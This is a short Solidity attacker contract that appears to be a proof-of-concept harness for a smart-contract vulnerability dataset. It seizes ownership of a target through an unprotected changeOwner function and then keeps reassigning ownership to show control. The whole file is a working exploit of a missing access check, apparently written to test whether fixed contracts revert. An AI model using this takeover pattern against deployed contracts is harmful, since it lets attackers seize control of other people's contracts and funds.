pragma solidity ^0.4.24;
import "../dataset/access_control/unprotected0.sol";

contract UnprotectedAttacker {
    Unprotected public target;

    function UnprotectedAttacker(address _target) public {
        target = Unprotected(_target);
    }

    // Takes over ownership via the unprotected changeOwner function.
    // On a fixed contract (onlyowner), this call reverts and the whole
    // attack() transaction fails.
    function attack() public {
        target.changeOwner(address(this));
    }

    // After a successful takeover the attacker (now owner) can keep
    // reassigning ownership, proving control.
    function proveControl(address _to) public {
        target.changeOwner(_to);
    }
}
